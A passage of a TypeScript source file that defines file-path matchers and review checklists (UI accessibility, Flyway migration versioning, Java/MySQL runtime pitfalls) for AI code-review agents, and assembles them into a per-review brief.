  /^(?:packages|apps|libs?|services?|examples?|tools?|android|ios)\/(?:[^/]+\/)(?:(?!src\/|lib\/|source\/)[^/]+\/)?(?:build|out)\//i;
const UI_NON_PROD_DIR =
  /(?:^|\/)(?:__tests__|__mocks__|__stories__|stories|__snapshots__|\.storybook|storybook-static|\.next|\.nuxt|\.svelte-kit|\.output|test[-_]?(?:utils|helpers)|e2e[-_]?tests?|testing|tests?|e2e|cypress|playwright|dist|coverage|generated)\//i;
const UI_NON_PROD_FILE =
  /(?:^|[./-])(?:test|spec|test(?:[-_]?(?:utils|helpers))?|stories|story|e2e|cy|mocks?|generated|min)\.(?:[tj]sx|vue|svelte|astro|css|s[ac]ss|less)$/i;

const UI_USABILITY: PathRule = {
  title: 'User interfaces — usability and accessibility',
  // Matches production view templates and stylesheets across stacks while
  // staying silent on plain `.ts`/`.js`, `.html` (often static docs, coverage,
  // or email templates), test/story/fixture trees, `.github/` helper scripts,
  // and vendored or generated bundles. Every guard is end- or segment-anchored
  // with no nested quantifiers so matcher cost stays linear on attacker-shaped
  // PR paths.
  matches: (p) => {
    if (!UI_FILE_EXT.test(p)) return false;
    if (/^\.github\//i.test(p)) return false;
    if (UI_OUTPUT_ROOT.test(p)) return false;
    if (UI_NESTED_OUTPUT_ROOT.test(p)) return false;
    if (NOT_OURS.test(p)) return false;
    if (UI_NON_PROD_DIR.test(p)) return false;
    if (UI_NON_PROD_FILE.test(p)) return false;
    return true;
  },
  checklist: `A UI component can pass typecheck and unit tests while locking out keyboard or touch users, breaking in another theme, or stranding the user on an error or empty state. The general dimensions look for logic bugs and security holes; none of them routinely checks whether a real person can reach, read, and operate the control this diff added or changed.

**You are reviewing this diff, not auditing this file.** Pre-existing usability or styling weaknesses on lines this change does not touch are out of scope — the same rule as everywhere else. What is in scope: UI, interactions, and styles this diff **adds or changes**, and safeguards (accessibility attributes, keyboard/touch handlers, theme tokens, empty/error states, responsive rules) this diff **removes**.

**Prove every finding from the code — do not guess rendered layout from CSS.** You do not have a browser renderer here. Report only defects established by the markup, event handlers, state branches, or style declarations in the diff and its callers (for example, an action wired solely to \`:hover\`/\`onMouseEnter\` with no click/focus/touch path, or a fixed width/overflow rule that demonstrably clips content). Do not apply DOM/HTML-only requirements (such as ARIA attributes or CSS \`:hover\` rules) to non-DOM targets such as terminal UI (e.g. Ink) components.

**Blockers (Critical) — the user cannot reach, read, or safely complete the flow:**

- **Reachability gated on a single unsupported input mode.** A primary action or decision-critical state on a touch- or keyboard-capable UI that is reachable only via \`:hover\` / \`onMouseEnter\` (no click, tap, or focus path), or a clickable non-semantic element (\`<div onClick>\`, \`<span onClick>\`) added without keyboard focusability and activation (\`Enter\`/\`Space\`) or native button/link semantics.
- **Unlabeled interactive controls or broken dialog/overlay focus.** In DOM/browser UIs, a new icon-only button or input with no accessible name (\`aria-label\`, visible label, or \`aria-labelledby\`), or a new/changed modal, drawer, or popover that leaves keyboard focus unreachable or unrecoverable on open/close, cannot be dismissed with \`Escape\`, or bypasses the project's shared portal/layering root so it renders clipped or unstyled.
- **Broken non-happy states on a newly added or changed flow.** A data-driven view or async action this diff introduces or alters that breaks on empty, loading, error, disabled, or extreme-length input — leaving raw \`undefined\`/\`NaN\`, an unguarded double-submit, a button stuck disabled after an error, or a dead end with no recovery path.
- **Theme or contrast breakage.** In a project that uses semantic design tokens, CSS custom properties, or light/dark theme palettes, newly added hard-coded raw colors (or removed theme tokens) that make text, borders, or focus indicators unreadable in another supported theme.
- **Destructive action bypassing confirmation or silently dropping user input.** A new or changed delete/reset/overwrite control that bypasses the codebase's confirmation or undo pattern, or wipes unsaved user input without warning.

**Recommendations (Suggestion) — anchored to this codebase's own primitives or concrete user cost:**

- **Reinventing an existing shared UI primitive or design token.** When the diff hand-rolls a button, modal, dropdown, tooltip, portal, or raw color/spacing set alongside a shared component or token system already present in the repository, name the exact existing primitive or token and the concrete divergence it causes (focus handling, theme drift, portal clipping). Verify the primitive exists in the repo — never invent one.
- **Persistent chrome or redundant surface without an idle/empty collapse path.** When the diff adds a new always-visible banner, status bar, card, or menu entry that duplicates an existing control in the same region or stays rendered with nothing actionable (zero counts, empty state, or an action the system already performs automatically), report the concrete duplication or persistent screen-space cost for the maintainer to weigh — as a Suggestion, never Critical unless it actually obscures or breaks the primary workflow.
- **Avoidable interaction friction.** E.g. resetting scroll, filter, or form input on an unrelated update, or splitting a tightly coupled step into extra clicks when neighboring controls handle it inline.

**Not a finding, ever:**

- Subjective aesthetic preferences: alternative colors, border radii, shadows, icon choices, micro-spacing tweaks, or copy/wording polish when the label is already clear and accurate.
- Asking to add unrequested UI chrome (extra banners, explanatory helper cards, decorative borders, badges, or tooltips) where a minimal surface is already clear — adding UI is a cost, not a default improvement.
- Asking to restyle, modernize, or "unify" untouched neighboring components or stable stylesheets outside the diff.
- Speculative visual claims that cannot be established from code alone ("might look cramped on mobile" with no explicit fixed-width, non-wrapping, or overflow-clipping cause in the diff).
- Applying DOM/browser-only rules to terminal UI (Ink) or other non-DOM view code.

**Favour precision over recall here.** A subjective UI nit is the fastest way to make an author stop reading the entire review. Every finding needs a concrete user-facing failure scenario — the user action or state, the broken or costly outcome, and the exact code path or existing repository primitive that anchors it.`,
};

const FLYWAY_MIGRATIONS: PathRule = {
  title: 'Flyway database migrations',
  // Matches standard SQL/Java Flyway migration directories and this repo's
  // managed-schema directory using a single linear-time regex, excluding
  // vendored and fixture trees.
  matches: (p) =>
    !NOT_OURS.test(p) &&
    /(?:^|\/)src\/main\/(?:resources\/db\/(?:migration|managed-schema)|java\/db\/migration)\//i.test(
      p,
    ),
  checklist: `Flyway version numbers share a single global sequence, and a migration check that passed on the PR head goes stale as soon as another PR merges with the same version.

**You are reviewing this diff, not auditing this file.** Do **not** run \`git checkout\`, \`git stash\`, or an in-place merge against the shared review worktree.

**Blockers (Critical):**

- **Version number collision against current \`origin/main\` or open PRs.** Compare every added migration version against **current** \`origin/main\` read-only (e.g. \`git ls-tree -r --name-only origin/main -- <migration-dir>\` or a read-only trial merge in a disposable scratch tree) and note open PRs claiming the same number. SQL and Java migrations in shared Flyway locations share one version sequence.
- **Migration placed in an inactive or retired directory.** Verify the file lands in the project's active configured Flyway location rather than a retired directory where Flyway will silently ignore it.
- **Editing an already-shipped migration in place** instead of adding a new strictly higher version, which breaks Flyway checksum validation on existing databases (unless the repository explicitly authorizes a reset).`,
};

const SDK_JAVA_RUNTIME: PathRule = {
  title: 'Java SDK & Managed Agent Server — runtime, SQL, and serialization',
  // Scoped to this repository's Java SDK and Managed Agent Server modules so
  // external Java repositories do not receive MySQL/MariaDB/fastjson2/Spring
  // rules that do not apply to their stack. Linear-time segment checks only.
  matches: (p) =>
    /^packages\/(?:sdk-java|managed-agent-server)\//i.test(p) &&
    (/\.java$/i.test(p) ||
      /(?:^|\/)application(?:-[^/]+)?\.(?:ya?ml|properties)$/i.test(p)),
  outOfScope: isOutOfScope,
  checklist: `These defect classes pass unit tests and H2 suites while failing under concurrency, real MySQL/MariaDB, or cross-language wire validation.

**You are reviewing this diff, not auditing this file.** Only lines this diff adds or changes (and paths it newly reaches) are in scope.

**Blockers (Critical) — runtime, locking, SQL, and wire correctness:**

- **JDK 21 virtual-thread pinning.** Holding \`synchronized\` or \`Object.wait\` across blocking I/O, or performing blocking I/O inside \`ConcurrentHashMap.computeIfAbsent\`, pins the carrier thread. With as many concurrent callers as cores (4 on CI runners), the whole server wedges.
- **Plain read before \`SELECT … FOR UPDATE\` under \`REPEATABLE READ\`.** Reading a row before locking fixes the snapshot, so subsequent locked updates act on stale state under concurrency while single-threaded tests stay green.
- **Collation and index hazards.** Case-insensitive collations can allow cross-tenant reads; \`PAD SPACE\` makes \`'id'\` and \`'id '\` collide as the same key; a \`CAST\`/\`CONCAT\` predicate on an indexed column prevents index use and widens row locks (\`ERROR 1205\`).
- **MySQL 8.4 \`CHECK\` violations raise \`UncategorizedSQLException\`, not \`DataIntegrityViolationException\`.** The CI integration lane runs MariaDB only, so catching only \`DataIntegrityViolationException\` breaks on MySQL 8.4.
- **MariaDB with Connector/J drops fractional seconds on bound timestamps.** Do not rely on sub-second precision surviving a bound timestamp round-trip without explicit handling.
- **Database versus JVM time-zone mismatch.** Mixing session/database local time with JVM default time zone skews TTLs, leases, and range comparisons.
- **fastjson2 omits \`null\` map values.** The Java SDK encodes with fastjson2, which drops \`null\` map entries by default, causing TypeScript validators with closed keys to reject the payload.
- **Spring Boot configuration binding traps.** Public setters on \`@ConfigurationProperties\` classes are bound automatically, and bare numbers in \`Duration\` properties carry an implicit unit (default milliseconds unless annotated or suffixed).

**Performance & test-evidence checks (Suggestion unless unbounded/incorrect):**

- **A predicate on an off-page \`BLOB\` column** materialises the LOB during scan or filter.
- **H2 hides most of the above.** When a change touches SQL locking, collations, \`CHECK\` constraints, timestamps, time zones, or schema semantics, ask for a MySQL/MariaDB integration test rather than accepting H2 alone.`,
};

/** Every rule, in the order their checklists are appended. */
export const PATH_RULES: PathRule[] = [
  GITHUB_ACTIONS,
  SHELL_LANES,
  JAVA,
  SDK_JAVA_RUNTIME,
  FLYWAY_MIGRATIONS,
  CONTRACT_DOCS,
  UI_USABILITY,
];

function isOutOfScope(p: string): boolean {
  return (
    /src\/(test|integrationTest|integTest|androidTest|testFixtures)\//i.test(
      p,
    ) ||
    /(?:^|\/)(?:package-info|module-info)\.java$/i.test(p) ||
    /(?:^|\/)(?:target|build)\/(?:generated-sources|generated-test-sources|generated)\//i.test(
      p,
    )
  );
}

/**
 * The triggering paths named in a rule's heading — capped. A workflow rule
 * matches one or two files; a Java rule matches every source file in a large
 * PR, and listing hundreds of paths in the heading of every agent's brief is
 * ~11 KB of a list the agent already has from its file table. Name the first
 * few and a count; the checklist, not the path list, is what the heading is
 * for.
 */
function describePaths(rule: PathRule, which: readonly string[]): string {
  const CAP = 10;
  // Paths a rule's own checklist scopes out (the JAVA rule's test, generated,
  // and info-only sources) go after the paths the checklist is written for, so
  // a PR that is mostly such files must not fill the capped heading with them.
  // A rule without such a scoping keeps diff order — the lane rule's test
  // scripts are its primary subject, not noise to demote.
  const demoted = rule.outOfScope ?? (() => false);
  const prod = which.filter((p) => !demoted(p));
  const rest = which.filter((p) => demoted(p));
  const ordered = [...prod, ...rest];
  const shown = ordered.slice(0, CAP).map(inertPath).join(', ');
  return ordered.length <= CAP
    ? shown
    : `${shown}, …and ${ordered.length - CAP} more`;
}

/**
 * The checklists that govern `paths`, as a brief section — or `''` when none do.
 *
 * Scoped to what the agent can actually see. An agent whose territory holds no
 * workflow is not handed the workflow checklist: a rule that fires on every review
 * is a rule that gets skimmed, and this one has to be read.
 */
export function pathRulesFor(paths: readonly string[]): string {
  const hit = PATH_RULES.filter((r) => paths.some((p) => r.matches(p)));
  if (hit.length === 0) return '';
  const parts = ['## Rules for the files in front of you', ''];
  for (const r of hit) {
    const which = paths.filter((p) => r.matches(p));
    parts.push(
      `### ${r.title} — ${describePaths(r, which)}`,
      '',
      r.checklist,
      '',
    );
  }
  return parts.join('\n').trimEnd();
}
